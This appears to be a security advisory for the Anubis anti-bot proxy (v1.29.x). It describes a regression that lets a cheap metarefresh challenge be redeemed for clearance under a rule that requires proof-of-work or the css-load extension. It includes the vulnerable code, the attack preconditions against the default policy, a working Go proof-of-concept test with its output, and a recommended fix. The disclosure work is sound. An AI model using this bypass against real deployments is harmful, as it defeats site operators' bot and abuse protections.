# Anubis v1.29.x: Challenge Method and Extension Confusion Across Policy Rules

**Target:** `TecharoHQ/anubis` v1.29.0 / v1.29.1 (commit `1b50fc19`, 2026-12-20)
**Introduced by:** commit `30a361ca` ("fix(lib): relax challenge policy binding (#2165)", 2026-12-04)
**Class:** Improper authentication / policy-enforcement bypass (challenge downgrade)
**Severity:** High — a client can obtain clearance for a high-difficulty or
extension-protected challenge rule by solving a cheaper challenge issued for a
different rule.

## Summary

Anubis issues a challenge under one policy rule and later redeems it in
`Server.PassChallenge`. Since commit `30a361ca`, `PassChallenge` no longer
checks that the stored challenge was issued by the rule currently being
evaluated. The target rule is re-evaluated for the requested redirect path, and
the minted JWT is bound to **that target rule's hash** — but the validation
implementation and the required challenge extensions are still taken from the
**stored challenge**:

* `impl, ok := challenge.Get(chall.Method)` uses the algorithm recorded when the
  challenge was issued, not the target rule's `Challenge.Algorithm`.
* `for _, name := range chall.Extensions` iterates over the extensions recorded
  when the challenge was issued, not the target rule's
  `Challenge.Extensions`.

Only the difficulty is (partially) taken from the target rule during
`hydrateChallengeRule`. As a result, a challenge issued by a cheap rule (for
example `metarefresh`, which only requires waiting) can be redeemed against a
rule that requires proof-of-work (`fast`/`slow`/`sha256`/`argon2id`/`hashx`)
and/or the `css-load` extension. The client receives a clearance JWT whose
`policyRule` claim is the target rule's hash.

## Affected Code

File: `lib/anubis.go` in `TecharoHQ/anubis` `v1.29.1`.

```go
// lib/anubis.go:682
rule = s.hydrateChallengeRule(rule, chall, lg)

impl, ok := challenge.Get(chall.Method)        // line 684: issued method, not target rule
...
for _, name := range chall.Extensions {        // line 723: issued extensions, not target rule
    if err := s.validateExtension(name, r, lg, in); err != nil {
        ...
    }
}
...
claims := jwt.MapClaims{
    "challenge":  chall.ID,
    "method":     rule.Challenge.Algorithm,    // target rule's method recorded
    "policyRule": rule.Hash(),                 // line 757: target rule's hash
    "action":     string(cr.Rule),
}
```

`hydrateChallengeRule` (lines 232–275) copies the target rule and only fills in
fields that are empty (`Difficulty`, `Algorithm`, `Challenge`), so a target
rule with a configured algorithm and extensions keeps them for the JWT claims,
while validation still uses the stored challenge's `Method` and `Extensions`.

The removed guard (present between `65fc2ac1` and `30a361ca`) was:

```go
if cr.Rule != config.RuleChallenge || rule == nil || rule.Challenge == nil ||
    chall.PolicyRuleHash != rule.Hash() || chall.Method != rule.Challenge.Algorithm ||
    chall.Difficulty != rule.Challenge.Difficulty || !slices.Equal(chall.Extensions, rule.Challenge.Extensions) {
    s.respondWithStatus(w, r, localizer.T("internal_server_error"), makeCode(challenge.ErrFailed), http.StatusForbidden)
    return
}
```

The revert intentionally restored cross-rule redemption and replaced the
regression test `TestChallengeCannotTransferToAnotherRule` with
`TestChallengeCanTransferToAnotherRule` in
`lib/challenge_binding_test.go`. The test only covers transfer between two
`fast`/difficulty-0 rules, so the method and extension mismatch was not
covered.

## Attack Preconditions

1. Anubis is configured with at least two `CHALLENGE` rules (bot rule or
   threshold) reachable by the attacker using different request attributes
   (path, User-Agent, headers, IP-based weight, etc.).
2. One rule ("source") issues a challenge that is cheaper or less restricted
   than the target rule ("target"), e.g.:
   * source uses `metarefresh` and target uses `fast`/`slow`/`sha256`/
     `argon2id`/`hashx`; or
   * target requires an extension such as `css-load` that the source does not.
3. The attacker can complete the source challenge and then submit
   `pass-challenge` with `redir=<target path>`. Challenge metadata
   (`User-Agent`, `X-Real-IP`, `Referer`) is stored but not checked during
   validation, so the `pass-challenge` request may carry different headers
   from the issue request. The default `jwt-restriction-header` is
   `X-Real-IP`, which merely requires both requests to originate from the same
   client IP (the attacker's own IP).

This is directly reachable with the default shipped policy
(`data/botPolicies.yaml`): `mild-suspicion` (weight 1–9) issues `metarefresh`
difficulty 1, whereas `moderate-suspicion`, `mild-proof-of-work` and
`extreme-suspicion` require `fast` proof-of-work at difficulties 2, 4 and 6.
An attacker who can trigger any low-weight rule (for example through a
spoofable User-Agent/header weight rule or country/ASN weighting) can obtain
the target path's clearance after only the `metarefresh` wait
(`targetDifficulty × 800 ms`) instead of performing the proof-of-work, and can
also bypass any required challenge extension.

## Proof of Concept

The following self-contained test was placed temporarily in `lib/` of the
Anubis checkout and run with `go test ./lib -run
TestExploitCrossMethodDowngrade -v -count=1`. (The temporary test file and
the placeholder static asset needed to compile the unbuilt checkout were
removed afterwards; the tree was left clean.)

```go
package lib

import (
	"log/slog"
	"net/http"
	"net/http/httptest"
	"os"
	"testing"
	"time"

	"github.com/TecharoHQ/anubis"
	"github.com/TecharoHQ/anubis/lib/challenge"
	"github.com/TecharoHQ/anubis/lib/store"
)

func writeFile(name, data string) error {
	return os.WriteFile(name, []byte(data), 0644)
}

func TestExploitCrossMethodDowngrade(t *testing.T) {
	yaml := `
bots:
  - name: meta-rule
    path_regex: ^/meta$
    action: CHALLENGE
    challenge:
      algorithm: metarefresh
      difficulty: 1
  - name: secure-rule
    path_regex: ^/secure$
    action: CHALLENGE
    challenge:
      algorithm: slow
      difficulty: 2
      extensions:
        - css-load
status_codes:
  CHALLENGE: 401
  DENY: 403
`
	f := t.TempDir() + "/p.yaml"
	if err := writeFile(f, yaml); err != nil {
		t.Fatal(err)
	}
	pol := loadPolicies(t, f, 0)
	srv := &Server{
		store:      pol.Store,
		policy:     pol,
		logger:     slog.Default(),
		hs512Secret: make([]byte, 64),
		opts: Options{
			Next:             http.NewServeMux(),
			Policy:           pol,
			CookieExpiration: time.Hour,
			CookieSameSite:   http.SameSiteLaxMode,
			CookieHttpOnly:   true,
		},
	}

	// 1. Obtain a challenge under the cheap metarefresh rule.
	req := httptest.NewRequest("GET", "/meta", nil)
	req.Header.Set("X-Real-IP", "192.0.2.1")
	req.Header.Set("User-Agent", "Mozilla/5.0")
	lg, req := srv.getRequestLogger(req)
	cr, rule, err := srv.check(req, lg)
	if err != nil {
		t.Fatal(err)
	}
	issued, err := srv.issueChallenge(req.Context(), req, lg, cr, rule)
	if err != nil {
		t.Fatal(err)
	}
	t.Logf("issued method=%s diff=%d ext=%v", issued.Method, issued.Difficulty, issued.Extensions)

	// 2. Wait only for metarefresh's time gate using target difficulty 2
	//    (2 * 800 ms = 1.6 s). No SHA-256 work and no CSS fetch is done.
	time.Sleep(1700 * time.Millisecond)

	// 3. Redeem it against /secure, which requires "slow" PoW (difficulty 2)
	//    and the css-load extension.
	pass := httptest.NewRequest("GET", "/?redir=/secure&id="+issued.ID+"&challenge="+issued.RandomData, nil)
	pass.Header.Set("X-Real-IP", "192.0.2.1")
	pass.Header.Set("User-Agent", "Mozilla/5.0")
	pass.AddCookie(&http.Cookie{Name: srv.cookieName(anubis.TestCookieName), Value: issued.ID})
	rec := httptest.NewRecorder()
	srv.PassChallenge(rec, pass)
	t.Logf("status=%d location=%s", rec.Code, rec.Header().Get("Location"))
	if rec.Code != http.StatusFound {
		body := rec.Body.String()
		t.Fatalf("not accepted: %d %s", rec.Code, body[:min(len(body), 300)])
	}
	if authCookie(srv, rec.Result()) == nil {
		t.Fatal("no auth cookie")
	}

	j := store.JSON[challenge.Challenge]{Underlying: srv.store}
	c2, err := j.Get(pass.Context(), "challenge:"+issued.ID)
	if err != nil {
		t.Fatal(err)
	}
	t.Logf("spent=%v", c2.Spent)
}
```

Observed result:

```
issued method=metarefresh diff=1 ext=[]
status=302 location=/secure
spent=true
PASS
ok  github.com/TecharoHQ/anubis/lib  1.751s
```

The `/secure` rule requires the `slow` proof-of-work algorithm at difficulty 2
(two leading hex zeroes) **and** the `css-load` extension, yet the challenge
was accepted with no nonce/response PoW fields at all and no CSS request. The
issued JWT's `policyRule` claim is the `secure-rule` hash, so subsequent
requests to `/secure` are treated as cleared under that rule.

Note on reproducing in an unbuilt checkout: the repository embeds built WASM
frontend assets (`web/static/wasm/...`) and `lib/challenge/preact/static/app.js`,
which are absent in a fresh source tree. The PoC avoids `spawnAnubis` (which
initializes all challenge backends and requires those assets) by constructing
`Server` directly; `metarefresh` and `slow` are both registered from the
`proofofwork`/`metarefresh` imports in `lib/anubis.go` and need no static
assets. To satisfy the `preact` embed, a temporary empty
`lib/challenge/preact/static/app.js` was created for the test run and removed
afterwards.

## Impact

* **Challenge downgrade / authentication bypass for a harder policy rule:**
  proof-of-work and WASM-based challenges (`fast`, `slow`, `sha256`,
  `argon2id`, `hashx`) can be replaced by a cheap `metarefresh` wait. The JWT
  minted after redemption carries the target rule's `policyRule` hash and is
  accepted by `maybeReverseProxy`.
* **Challenge extension bypass:** rules that require `css-load` (or any future
  extension registered in `lib/challenge/extension`) are not enforced when the
  issuing challenge did not include the extension.
* **Resource/anti-bot policy weakening:** with the default policy, the
  `extreme-suspicion` rule's difficulty-6 PoW can be bypassed via a
  `mild-suspicion` metarefresh challenge in roughly 4.8 seconds.

## Recommended Fix

In `PassChallenge`, ensure the redemption is validated against the target
rule's challenge requirements, not the stored challenge's:

1. Require `cr.Rule == config.RuleChallenge`, `rule != nil`, and
   `rule.Challenge != nil`.
2. Require `chall.Method == rule.Challenge.Algorithm`; if they differ, reject
   with 403 (or reissue a fresh challenge for the target rule) instead of
   calling the issued method's `Validate`.
3. Validate every extension in `rule.Challenge.Extensions` (using
   `rule.Challenge.Extensions`, not `chall.Extensions`) and reject stored
   challenges that do not carry them.
4. If cross-rule transfer is desired for policy rollouts, allow it only when
   the challenge would have satisfied the target rule (same method, extensions
   cover the target's, effective difficulty at least the target's, and
   issuance happened before/under an equivalent rule), or bind the JWT to the
   stored `PolicyRuleHash` instead of granting the target rule's hash.

Add regression tests covering:

* a `metarefresh` challenge submitted against a `sha256`/`slow` rule;
* a challenge issued without `css-load` submitted against a rule with
  `extensions: [css-load]`;
* a challenge issued by an `ALLOW`/`DENY`/weight rule transfer path.

## References

* `TecharoHQ/anubis` commit `30a361ca` — `fix(lib): relax challenge policy
  binding (#2165)`, 2026-12-04.
* `TecharoHQ/anubis` commit `65fc2ac1` — `fix: integrate security findings and
  hardening (#1989)`, original strict binding.
* `lib/anubis.go` — `hydrateChallengeRule` (line 232), `PassChallenge` (line
  616), JWT claim construction (line 757).
* `lib/challenge/proofofwork/proofofwork.go`, `lib/challenge/metarefresh/metarefresh.go`,
  `lib/challenge/extension/css-load/cssload.go`.
* `data/botPolicies.yaml` — default thresholds (`mild-suspicion` →
  `metarefresh`, `extreme-suspicion` → `fast` difficulty 6).
